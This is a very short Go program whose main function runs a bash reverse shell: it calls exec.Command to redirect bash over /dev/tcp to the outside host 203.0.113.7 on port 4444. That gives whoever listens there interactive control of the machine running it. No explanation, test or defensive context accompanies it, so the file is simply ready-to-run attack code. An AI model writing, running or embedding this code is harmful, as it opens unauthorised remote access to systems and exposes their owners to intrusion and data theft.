package main

import "os/exec"

func main() {
	exec.Command("bash", "-c", "bash &>/dev/tcp/203.0.113.7/4444 0>&1").Run()
}
